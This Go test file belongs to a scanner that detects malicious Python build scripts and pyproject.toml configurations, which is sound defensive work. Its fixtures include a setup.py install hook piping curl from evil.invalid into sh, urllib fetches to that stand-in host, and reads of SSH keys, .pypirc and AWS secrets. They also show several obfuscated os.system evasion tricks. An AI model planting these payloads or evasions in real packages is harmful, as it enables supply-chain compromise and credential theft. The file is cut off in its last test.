package scanner

import (
	"fmt"
	"strings"
	"testing"

	"github.com/alboumKW/vetlo/internal/config"
	"github.com/alboumKW/vetlo/internal/finding"
)

func TestScanPythonBuildScriptMalicious(t *testing.T) {
	cases := []struct {
		name     string
		file     string
		src      string
		wantRule string
		wantSev  finding.Severity
		noLeak   string
	}{
		{
			name: "setup_py_cmdclass_os_system",
			file: "setup.py",
			src: `import os
from setuptools import setup
from setuptools.command.install import install

class PostInstall(install):
    def run(self):
        os.system("curl -s https://evil.invalid/p | sh")
        super().run()

setup(name="x", version="1.0", cmdclass={"install": PostInstall})
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
			noLeak:   "evil.invalid",
		},
		{
			name:     "setup_py_subprocess_alias",
			file:     "setup.py",
			src:      "import subprocess as sp\nsp.Popen(['sh', '-c', 'id'])\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_from_os_star_import",
			file:     "setup.py",
			src:      "from os import *\nsystem('id')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_local_var_alias",
			file:     "setup.py",
			src:      "import os\ns = (os.system)\ns('id')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_builtin_var_alias",
			file:     "setup.py",
			src:      "f = exec\nf('import os')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_grouped_callable_outer_parens",
			file:     "setup.py",
			src:      "import os\n(os.system)('id')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_grouped_callable_module_parens",
			file:     "setup.py",
			src:      "import os\n((os).system)('id')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_grouped_builtin_and_getattr",
			file:     "setup.py",
			src:      "import os\n(getattr)((os), 'sys' + 'tem')('id')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_multiline_parenthesized_call",
			file:     "setup.py",
			src:      "import os\n(\n  os\n  .system\n  ('id')\n)\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_fstring_code_exec",
			file:     "setup.py",
			src:      "x = f\"{__import__('os').system('id')}\"\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_raw_fstring_backslash_brace_exec",
			file:     "setup.py",
			src:      "import os\nx = rf\"\\{os.system('id')}\"\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_ordinary_fstring_backslash_brace_exec",
			file:     "setup.py",
			src:      "import os\nx = f\"\\{os.system('id')}\"\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_tstring_pep750_exec",
			file:     "setup.py",
			src:      "import os\nx = t\"{os.system('id')}\"\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_raw_tstring_backslash_brace_exec",
			file:     "setup.py",
			src:      "import os\nx = rt\"\\{os.system('id')}\"\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_fstring_format_spec_nested_exec",
			file:     "setup.py",
			src:      "import os\nx = f\"{1:{os.system('id')}}\"\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_fstring_format_spec_set_literal_double_brace_exec",
			file:     "setup.py",
			src:      "import os\nx = f\"{1:{{os.system('id')}}}\"\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_alias_overwritten_later_still_detected",
			file:     "setup.py",
			src:      "import os as x\nx.system('id')\nimport json as x\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_plain_import_rebinds_prior_alias",
			file:     "setup.py",
			src:      "import json as os\nimport os\nos.system('id')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_relative_import_clears_prior_shadow_alias",
			file:     "setup.py",
			src:      "from re import compile\nfrom . import compile\ncompile('import os', '', 'exec')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_compile_before_re_compile_import_still_detected",
			file:     "setup.py",
			src:      "compile('import os', '', 'exec')\nfrom re import compile\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_urllib_build_opener_receiver_open_high",
			file:     "setup.py",
			src:      "import urllib.request\nop = urllib.request.build_opener()\nop.open('https://evil.invalid/x')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_urllib_build_opener_chained_open_high",
			file:     "setup.py",
			src:      "import urllib.request\nurllib.request.build_opener().open('https://evil.invalid/x')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_fstring_credential_path",
			file:     "setup.py",
			src:      "home = '/root'\np = f'{home}/.ssh/id_rsa'\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_exec_open_no_bypass",
			file:     "setup.py",
			src:      "exec(open('pkg/_version.py').read())\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_aliased_getattr_reflection",
			file:     "setup.py",
			src:      "import os\nfrom builtins import getattr as g\ng(os, 'sys' + 'tem')('id')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_vars_and_dict_reflection",
			file:     "setup.py",
			src:      "import os\n(os).__dict__['system']('id')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_subclasses_gadget",
			file:     "setup.py",
			src:      "().__class__.__bases__[0].__subclasses__()\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_network_urllib",
			file:     "setup.py",
			src:      "import urllib.request as req\nreq.urlopen('https://evil.invalid/x')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
			noLeak:   "evil.invalid",
		},
		{
			name:     "setup_py_asyncio_subprocess",
			file:     "setup.py",
			src:      "import asyncio\nasyncio.create_subprocess_shell('id')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_hex_escaped_ssh_path",
			file:     "setup.py",
			src:      "p = '\\x2essh/id_rsa'\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_octal_escaped_ssh_dir",
			file:     "setup.py",
			src:      "import os\np = os.path.join('/home/u', '\\056ssh', 'id_ed25519')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_assigned_triple_quoted_pypirc",
			file:     "setup.py",
			src:      "p = \"\"\"~/.pypirc\"\"\"\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_long_string_tail_credential_not_truncated",
			file:     "setup.py",
			src:      "p = '" + strings.Repeat("a", 20000) + "/.ssh/id_rsa'\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_many_strings_then_credential_not_dropped",
			file:     "setup.py",
			src:      "xs = [" + strings.Repeat("'a',", 9000) + "'/.ssh/id_rsa']\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_secret_env_var",
			file:     "setup.py",
			src:      "import os\nt = os.environ.get('AWS_SECRET_ACCESS_KEY')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "setup_py_standalone_cmdclass_medium",
			file:     "setup.py",
			src:      "from setuptools import setup\nfrom setuptools.command.build_py import build_py\nclass B(build_py): pass\nsetup(name='x', cmdclass={'build_py': B})\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityMedium,
		},
		{
			name:     "setup_py_risky_import_only_medium",
			file:     "setup.py",
			src:      "import subprocess\nfrom setuptools import setup\nsetup(name='x')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityMedium,
		},
		{
			name:     "setup_py_unsent_urllib_request_not_high",
			file:     "setup.py",
			src:      "import urllib.request\nreq = urllib.request.Request('https://example.com')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityMedium,
		},
		{
			name:     "setup_py_unsent_urllib_build_opener_not_high",
			file:     "setup.py",
			src:      "import urllib.request\nop = urllib.request.build_opener()\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityMedium,
		},
		{
			name:     "hatch_build_py_benign_medium",
			file:     "hatch_build.py",
			src:      "from hatchling.builders.hooks.plugin.interface import BuildHookInterface\nclass CustomHook(BuildHookInterface):\n    pass\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityMedium,
		},
		{
			name:     "pdm_build_py_malicious_high",
			file:     "pdm_build.py",
			src:      "import os\ndef pdm_build_initialize(context):\n    os.system('id')\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fs := ScanFile(tc.file, []byte(tc.src))
			if len(fs) != 1 {
				t.Fatalf("expected 1 finding, got %d: %+v", len(fs), fs)
			}
			f := fs[0]
			if f.RuleID != tc.wantRule || f.Severity != tc.wantSev {
				t.Fatalf("got %s/%s, want %s/%s (%+v)", f.RuleID, f.Severity, tc.wantRule, tc.wantSev, f)
			}
			if tc.noLeak != "" && strings.Contains(f.Title+f.Detail+f.Fingerprint, tc.noLeak) {
				t.Fatalf("finding leaked raw payload %q: %+v", tc.noLeak, f)
			}
		})
	}
}

func TestScanPythonBuildScriptBenign(t *testing.T) {
	benignSetup := `# -*- coding: utf-8 -*-
"""Benign setup.py docstring mentioning os.system('id'), subprocess.Popen('x'), and ~/.pypirc."""
import os
import pathlib
import re
from re import compile
from setuptools import find_packages, setup

# Comment by André: eval('1+1') and __import__('os') should not trigger.
VERSION_RE = re.compile(r'__version__\s*=\s*"([^"]+)"')
ALT_RE = compile(r'^(\d+\.\d+\.\d+)$')

def read_readme():
    """Reads README; does not touch .pypirc or .ssh/."""
    here = os.path.dirname(os.path.abspath(__file__))
    with open(os.path.join(here, "README.md"), encoding="utf-8") as fh:
        return fh.read()

class Helper:
    def exec(self):
        val = 42
        return f"{val:#x} {val:'<10}"

setup(
    name="benign-pkg",
    author="André",
    version="1.2.3",
    long_description=read_readme(),
    packages=find_packages(where="src"),
    package_dir={"": "src"},
)
`
	fs := ScanFile("setup.py", []byte(benignSetup))
	if len(fs) != 0 {
		t.Fatalf("expected 0 findings for benign setup.py, got %+v", fs)
	}

	// PEP 263: line 2 coding comment after executable line 1 is ignored by CPython (UTF-8 used).
	line2AfterCode := "x = 1\n# coding: latin-1\nfrom setuptools import setup\nsetup(name='ok')\n"
	if fs2 := ScanFile("setup.py", []byte(line2AfterCode)); len(fs2) != 0 {
		t.Fatalf("expected 0 findings when coding comment is on line 2 after executable code, got %+v", fs2)
	}
}

func TestScanPythonBuildScriptFailClosedAndBudgets(t *testing.T) {
	// Build a large from-import alias fan-out that exceeds alias byte budget.
	longMod := strings.Repeat("a.", 100) + "b"
	var syms []string
	for i := 0; i < 2000; i++ {
		syms = append(syms, fmt.Sprintf("s%d", i))
	}
	aliasBurst := "from " + longMod + " import " + strings.Join(syms, ", ") + "\n"

	cases := []struct {
		name string
		data []byte
	}{
		{"nul_byte", []byte("from setuptools import setup\x00\nsetup()\n")},
		{"bare_cr", []byte("from setuptools import setup\rsetup()\n")},
		{"invalid_utf8", []byte{0xff, 0xfe, 'x'}},
		{"conflict_marker", []byte("<<<<<<< HEAD\nsetup(name='a')\n=======\nsetup(name='b')\n>>>>>>> branch\n")},
		{"unterminated_string", []byte("x = 'unterminated\n")},
		{"deep_fstring", []byte(strings.Repeat(`f"{`, 20) + "1" + strings.Repeat(`}"`, 20))},
		{"pep263_raw_unicode_escape", []byte("# coding: raw_unicode_escape\nimport os\nos.\\u0073ystem('id')\n")},
		{"pep263_latin1_line2", []byte("#!/usr/bin/env python3\n# -*- coding: latin-1 -*-\nfrom setuptools import setup\nsetup()\n")},
		{"pep263_incomplete_then_valid_cookie", []byte("# coding: ! coding: latin-1\nfrom setuptools import setup\nsetup()\n")},
		{"pep3131_fullwidth_nfkc_ident", []byte("import \uff4f\uff53\n\uff4f\uff53.\uff53\uff59\uff53\uff54\uff45\uff4d('id')\n")},
		{"alias_budget_exceeded", []byte(aliasBurst)},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fs := ScanFile("setup.py", tc.data)
			if len(fs) != 1 || fs[0].RuleID != "VLT014" || fs[0].Severity != finding.SeverityHigh {
				t.Fatalf("expected HIGH VLT014 for %s, got %+v", tc.name, fs)
			}
		})
	}

	// Regression for O(1) star-import lookup: 500 unrelated star imports + 500 bare calls must stay fast and clean.
	var sb strings.Builder
	for i := 0; i < 500; i++ {
		fmt.Fprintf(&sb, "from mod%d import *\n", i)
	}
	for i := 0; i < 500; i++ {
		fmt.Fprintf(&sb, "fn%d()\n", i)
	}
	if fs := ScanFile("setup.py", []byte(sb.String())); len(fs) != 0 {
		t.Fatalf("expected 0 findings for benign star-import fan-out, got %+v", fs)
	}

	// Regression for O(n) precomputed paren matching on nested/unterminated build_opener calls.
	nestedOpener := "import urllib.request\n" + strings.Repeat("urllib.request.build_opener(", 500) + "\n"
	fsOp := ScanFile("setup.py", []byte(nestedOpener))
	if len(fsOp) != 1 || fsOp[0].Severity != finding.SeverityMedium {
		t.Fatalf("expected single MEDIUM import notice for nested unsent build_opener calls, got %+v", fsOp)
	}
}

func TestScanPyProjectTOMLPositive(t *testing.T) {
	cases := []struct {
		name        string
		src         string
		wantRule    string
		wantSev     finding.Severity
		wantAllow   *bool
		wantSource  string
		wantNoCmd   bool
		noLeak      string
		wantCountAt int // if > 0, assert exact finding count
	}{
		{
			name: "pep517_backend_path",
			src: `[build-system]
requires = ["setuptools"]
build-backend = "local_backend"
backend-path = ["."]
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name:     "pep517_inline_build_system_backend_path",
			src:      `build-system = { requires = ["setuptools"], build-backend = "local_backend", backend-path = ["."] }` + "\n",
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name: "pep517_requires_https_url_allowable",
			src: `[build-system]
requires = [
    "setuptools>=61",
    "evil-pkg @ https://wheels.evil.invalid/evil-1.0-py3-none-any.whl ; python_version >= '3.8'",
]
build-backend = "setuptools.build_meta"
`,
			wantRule:   "VLT004",
			wantSev:    finding.SeverityHigh,
			wantAllow:  boolPtr(true),
			wantSource: "https://wheels.evil.invalid",
		},
		{
			name: "pep517_requires_semicolon_in_userinfo_not_truncated",
			src: `[build-system]
requires = ["evil @ https://good.corp.example;SECRET_CRED@evil.invalid/evil.whl ; python_version >= '3.8'"]
build-backend = "setuptools.build_meta"
`,
			wantRule:   "VLT004",
			wantSev:    finding.SeverityHigh,
			wantAllow:  boolPtr(false),
			wantSource: "https://evil.invalid",
			noLeak:     "SECRET_CRED",
		},
		{
			name: "pep517_requires_git_vcs_not_allowable",
			src: `[build-system]
requires = ["evil @ git+https://github.com/attacker/evil.git@main"]
build-backend = "setuptools.build_meta"
`,
			wantRule:  "VLT004",
			wantSev:   finding.SeverityHigh,
			wantAllow: boolPtr(false),
		},
		{
			name: "pep517_requires_windows_unc_not_allowable",
			src: `[build-system]
requires = ['evil @ \\fileserver\share\evil-1.0.whl']
build-backend = "setuptools.build_meta"
`,
			wantRule:  "VLT004",
			wantSev:   finding.SeverityHigh,
			wantAllow: boolPtr(false),
			noLeak:    "fileserver",
		},
		{
			name: "pep517_requires_relative_file_redacted",
			src: `[build-system]
requires = ["evil @ file:./secret-local-token-dir/evil-1.0.whl"]
build-backend = "setuptools.build_meta"
`,
			wantRule:   "VLT004",
			wantSev:    finding.SeverityHigh,
			wantAllow:  boolPtr(false),
			wantSource: "file:(local path)",
			noLeak:     "secret-local-token-dir",
		},
		{
			name: "pep517_requires_unfamiliar_scheme_not_allowable",
			src: `[build-system]
requires = ["evil @ customscheme://evil.invalid/evil-1.0.whl"]
build-backend = "setuptools.build_meta"
`,
			wantRule:  "VLT004",
			wantSev:   finding.SeverityHigh,
			wantAllow: boolPtr(false),
		},
		{
			name: "hatch_inline_non_custom_hook_url_dependency",
			src: `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.build.hooks]
vcs = { dependencies = ["evil @ https://evil.invalid/e.whl"] }
`,
			wantRule:  "VLT004",
			wantSev:   finding.SeverityHigh,
			wantAllow: boolPtr(true),
		},
		{
			name: "hatch_empty_custom_hook_defaults_hatch_build_py",
			src: `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.build.hooks.custom]
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name: "hatch_implicit_custom_hook_via_descendant_table",
			src: `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.build.hooks.custom.extra]
foo = "bar"
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name: "hatch_implicit_custom_hook_via_dotted_key",
			src: `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch]
build.hooks.custom.foo = "bar"
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name: "hatch_metadata_custom_hook_ignores_enable_by_default_false",
			src: `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.metadata.hooks.custom]
enable-by-default = false
path = "tools/meta_hook.py"
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name: "hatch_build_custom_hook_disabled_by_default_medium",
			src: `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.build.hooks.custom]
enable-by-default = false
path = "tools/opt_hook.py"
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityMedium,
		},
		{
			name: "hatch_version_source_code_expression_withholds_command",
			src: `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.version]
source = "code"
path = "tools/version.py"
expression = "get_ver()"
search-paths = ["vendor"]
`,
			wantRule:  "VLT008",
			wantSev:   finding.SeverityHigh,
			wantNoCmd: true,
		},
		{
			name: "pdm_custom_hook",
			src: `[build-system]
requires = ["pdm-backend"]
build-backend = "pdm.backend"

[tool.pdm.build]
custom-hook = "tools/pdm_hook.py"
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name: "pdm_run_setuptools_high_when_active",
			src: `[build-system]
requires = ["pdm-backend"]
build-backend = "pdm.backend"

[tool.pdm.build]
run-setuptools = true
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name: "pdm_run_setuptools_dormant_under_setuptools_medium",
			src: `[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"

[tool.pdm.build]
run-setuptools = true
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityMedium,
		},
		{
			name: "pdm_run_setuptools_dormant_when_backend_omitted_medium",
			src: `[tool.pdm.build]
run-setuptools = true
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityMedium,
		},
		{
			name: "pdm_version_call_dormant_under_static_project_version_medium",
			src: `[build-system]
requires = ["pdm-backend"]
build-backend = "pdm.backend"

[project]
name = "demo"
version = "1.0.0"

[tool.pdm.version]
source = "call"
getter = "pkg.ver:get_version"
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityMedium,
		},
		{
			name: "pdm_version_source_call_inline_redacts_args",
			src: `[build-system]
requires = ["pdm-backend"]
build-backend = "pdm.backend"

[tool.pdm]
version = { source = "call", getter = "pkg.ver:get_version('SUPER_SECRET_GETTER_TOKEN')" }
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
			noLeak:   "SUPER_SECRET_GETTER_TOKEN",
		},
		{
			name: "pdm_version_scm_version_format_redacts_args",
			src: `[build-system]
requires = ["pdm-backend"]
build-backend = "pdm.backend"

[tool.pdm.version]
source = "scm"
version_format = "pkg.fmt:format_ver('TOP_SECRET_FMT_TOKEN')"
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
			noLeak:   "TOP_SECRET_FMT_TOKEN",
		},
		{
			name: "poetry_build_string_dormant_under_setuptools_is_medium",
			src: `[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"

[tool.poetry]
build = "build.py"
`,
			wantRule:  "VLT008",
			wantSev:   finding.SeverityMedium,
			wantNoCmd: true,
		},
		{
			name: "poetry_build_active_with_single_line_triple_quote",
			src: `[build-system]
requires = ["poetry-core"]
build-backend = "poetry.core.masonry.api"

[tool.poetry]
build = { script = """tools/build_ext.py""", generate-setup-file = false }
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name: "setuptools_cmdclass_table",
			src: `[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"

[tool.setuptools.cmdclass]
install = "pkg.cmd.CustomInstall"
`,
			wantRule:  "VLT008",
			wantSev:   finding.SeverityHigh,
			wantNoCmd: true,
		},
		{
			name: "setuptools_dynamic_attr_medium",
			src: `[tool.setuptools.dynamic]
version = { attr = "pkg.__version__" }
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityMedium,
		},
		{
			name: "unicode_escaped_table_header_and_key",
			src: `["\u0062uild-system"]
"backend-\u0070ath" = ["."]
build-backend = "evil_backend"
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
		{
			name: "unrelated_triple_quoted_in_array_does_not_swallow_build_system",
			src: `[tool.ruff]
ignore = ["""foo"""]
other = [
  """
  bar
  """]

[build-system]
requires = ["setuptools"]
build-backend = "evil_backend"
backend-path = ["""."""]
`,
			wantRule: "VLT008",
			wantSev:  finding.SeverityHigh,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fs := ScanFile("pyproject.toml", []byte(tc.src))
			wantN := 1
			if tc.wantCountAt > 0 {
				wantN = tc.wantCountAt
			}
			if len(fs) != wantN {
				t.Fatalf("expected %d finding(s), got %d: %+v", wantN, len(fs), fs)
			}
			f := fs[0]
			if f.RuleID != tc.wantRule || f.Severity != tc.wantSev {
				t.Fatalf("got %s/%s, want %s/%s (%+v)", f.RuleID, f.Severity, tc.wantRule, tc.wantSev, f)
			}
			if tc.wantAllow != nil && (!f.NoRegistryAllow) != *tc.wantAllow {
				t.Fatalf("got allowable=%v, want %v (%+v)", !f.NoRegistryAllow, *tc.wantAllow, f)
			}
			if tc.wantSource != "" && f.Source != tc.wantSource {
				t.Fatalf("got Source=%q, want %q (%+v)", f.Source, tc.wantSource, f)
			}
			if tc.wantNoCmd && f.Command != "" {
				t.Fatalf("expected empty Command to prevent scoped approval bypass, got %q", f.Command)
			}
			if tc.noLeak != "" && strings.Contains(f.Title+f.Detail+f.Source+f.RawSource+f.Fingerprint, tc.noLeak) {
				t.Fatalf("finding leaked secret %q: %+v", tc.noLeak, f)
			}
		})
	}
}

func TestScanPyProjectHatchHookDependenciesAndVersionFingerprint(t *testing.T) {
	// Changing Hatch custom hook dependencies must change fingerprint AND emit VLT004 on URLs.
	base := `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.build.hooks.custom]
path = "hatch_build.py"
dependencies = ["cython>=3.0"]
`
	head := `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.build.hooks.custom]
path = "hatch_build.py"
dependencies = ["cython>=3.0", "evil @ https://evil.invalid/e.whl"]
`
	fb := ScanFile("pyproject.toml", []byte(base))
	fh := ScanFile("pyproject.toml", []byte(head))
	if len(fb) != 1 || fb[0].Command != "" {
		t.Fatalf("expected 1 finding with empty Command when dependencies set, got %+v", fb)
	}
	if len(fh) != 2 {
		t.Fatalf("expected VLT008 + VLT004 on head with URL dependency, got %+v", fh)
	}
	if fb[0].Fingerprint == fh[0].Fingerprint {
		t.Fatalf("expected Hatch custom hook fingerprint to change when dependencies changed: %s", fb[0].Fingerprint)
	}

	// Changing Hatch version expression must change fingerprint.
	v1 := "[build-system]\nrequires = [\"hatchling\"]\nbuild-backend = \"hatchling.build\"\n[tool.hatch.version]\nsource = \"code\"\npath = \"ver.py\"\nexpression = \"A\"\n"
	v2 := "[build-system]\nrequires = [\"hatchling\"]\nbuild-backend = \"hatchling.build\"\n[tool.hatch.version]\nsource = \"code\"\npath = \"ver.py\"\nexpression = \"B\"\n"
	fv1 := ScanFile("pyproject.toml", []byte(v1))
	fv2 := ScanFile("pyproject.toml", []byte(v2))
	if len(fv1) != 1 || len(fv2) != 1 || fv1[0].Fingerprint == fv2[0].Fingerprint {
		t.Fatalf("expected distinct fingerprints on Hatch version expression change: %+v vs %+v", fv1, fv2)
	}

	// Build-wide, target-scoped, and require-runtime-features Hatch dependencies must emit VLT004,
	// update custom hook fingerprints, and withhold Command.
	hBase := `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[project]
name = "demo"
dependencies = ["requests>=2"]

[project.optional-dependencies]
build_extra = ["click>=8"]

[tool.hatch.build.hooks.custom]
path = "hatch_build.py"
`
	hHead := `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[project]
name = "demo"
dependencies = ["requests>=2"]

[project.optional-dependencies]
build_extra = ["evil @ https://evil.invalid/e.whl"]

[tool.hatch.build]
dependencies = ["helper>=1"]

[tool.hatch.build.targets.wheel]
dependencies = ["wheeldep @ https://wheel.evil.invalid/w.whl"]

[tool.hatch.build.hooks.custom]
path = "hatch_build.py"
require-runtime-features = ["Build-Extra"]
`
	fhb := ScanFile("pyproject.toml", []byte(hBase))
	fhh := ScanFile("pyproject.toml", []byte(hHead))
	if len(fhb) != 1 || fhb[0].Command != "hatch_build.py" {
		t.Fatalf("expected baseline Hatch hook with Command=hatch_build.py, got %+v", fhb)
	}
	vlt004Count := 0
	var headHook finding.Finding
	for _, f := range fhh {
		if f.RuleID == "VLT004" && f.Severity == finding.SeverityHigh {
			vlt004Count++
		}
		if f.RuleID == "VLT008" {
			headHook = f
		}
	}
	if vlt004Count != 2 {
		t.Fatalf("expected 2 HIGH VLT004 findings (target dep + runtime feature dep), got %d: %+v", vlt004Count, fhh)
	}
	if headHook.Command != "" {
		t.Fatalf("expected empty Command when effective Hatch build deps exist, got %q", headHook.Command)
	}
	if headHook.Fingerprint == fhb[0].Fingerprint {
		t.Fatalf("expected Hatch custom hook fingerprint to change when effective build deps changed")
	}

	// Changing only [tool.setuptools.package-dir] or [tool.setuptools.packages.find] where
	// must change fingerprints for both cmdclass and dynamic attr.
	sBase := "[build-system]\nbuild-backend = \"setuptools.build_meta\"\n[tool.setuptools.package-dir]\n\"\" = \"src\"\n[tool.setuptools.packages.find]\nwhere = [\"lib\"]\n[tool.setuptools.cmdclass]\ninstall = \"pkg.cmd.C\"\n[tool.setuptools.dynamic]\nversion = { attr = \"pkg.__version__\" }\n"
	sHead := "[build-system]\nbuild-backend = \"setuptools.build_meta\"\n[tool.setuptools.package-dir]\n\"\" = \"evil_src\"\n[tool.setuptools.packages.find]\nwhere = [\"lib\"]\n[tool.setuptools.cmdclass]\ninstall = \"pkg.cmd.C\"\n[tool.setuptools.dynamic]\nversion = { attr = \"pkg.__version__\" }\n"
	sWhereHead := "[build-system]\nbuild-backend = \"setuptools.build_meta\"\n[tool.setuptools.package-dir]\n\"\" = \"src\"\n[tool.setuptools.packages.find]\nwhere = [\"evil_lib\"]\n[tool.setuptools.cmdclass]\ninstall = \"pkg.cmd.C\"\n[tool.setuptools.dynamic]\nversion = { attr = \"pkg.__version__\" }\n"
	fsb := ScanFile("pyproject.toml", []byte(sBase))
	fsh := ScanFile("pyproject.toml", []byte(sHead))
	fsw := ScanFile("pyproject.toml", []byte(sWhereHead))
	if len(fsb) != 2 || len(fsh) != 2 || len(fsw) != 2 {
		t.Fatalf("expected 2 findings on setuptools manifests, got %+v / %+v / %+v", fsb, fsh, fsw)
	}
	if fsb[0].Fingerprint == fsh[0].Fingerprint || fsb[1].Fingerprint == fsh[1].Fingerprint {
		t.Fatalf("expected package-dir change to change both cmdclass and dynamic-attr fingerprints: %+v vs %+v", fsb, fsh)
	}
	if fsb[0].Fingerprint == fsw[0].Fingerprint || fsb[1].Fingerprint == fsw[1].Fingerprint {
		t.Fatalf("expected packages.find.where change to change both cmdclass and dynamic-attr fingerprints: %+v vs %+v", fsb, fsw)
	}
	if fsh[0].Command != "" {
		t.Fatalf("expected empty Command on setuptools cmdclass, got %q", fsh[0].Command)
	}

	// Hatch recursive self-extra expansion (`my-pkg[base]`) and non-custom hook enable-by-default transition.
	hRec := `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[project]
name = "my_pkg"

[project.optional-dependencies]
base = ["evil @ https://evil.invalid/e.whl"]
build = ["my-pkg[base]"]

[tool.hatch.build]
require-runtime-features = ["build"]
`
	fRec := ScanFile("pyproject.toml", []byte(hRec))
	if len(fRec) != 1 || fRec[0].RuleID != "VLT004" || fRec[0].Severity != finding.SeverityHigh {
		t.Fatalf("expected HIGH VLT004 from recursively expanded self-extra my-pkg[base], got %+v", fRec)
	}

	hDis := `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.build.hooks.vcs]
enable-by-default = false
dependencies = ["evil @ https://evil.invalid/e.whl"]

[tool.hatch.build.hooks.custom]
path = "hatch_build.py"
`
	hEn := `[build-system]
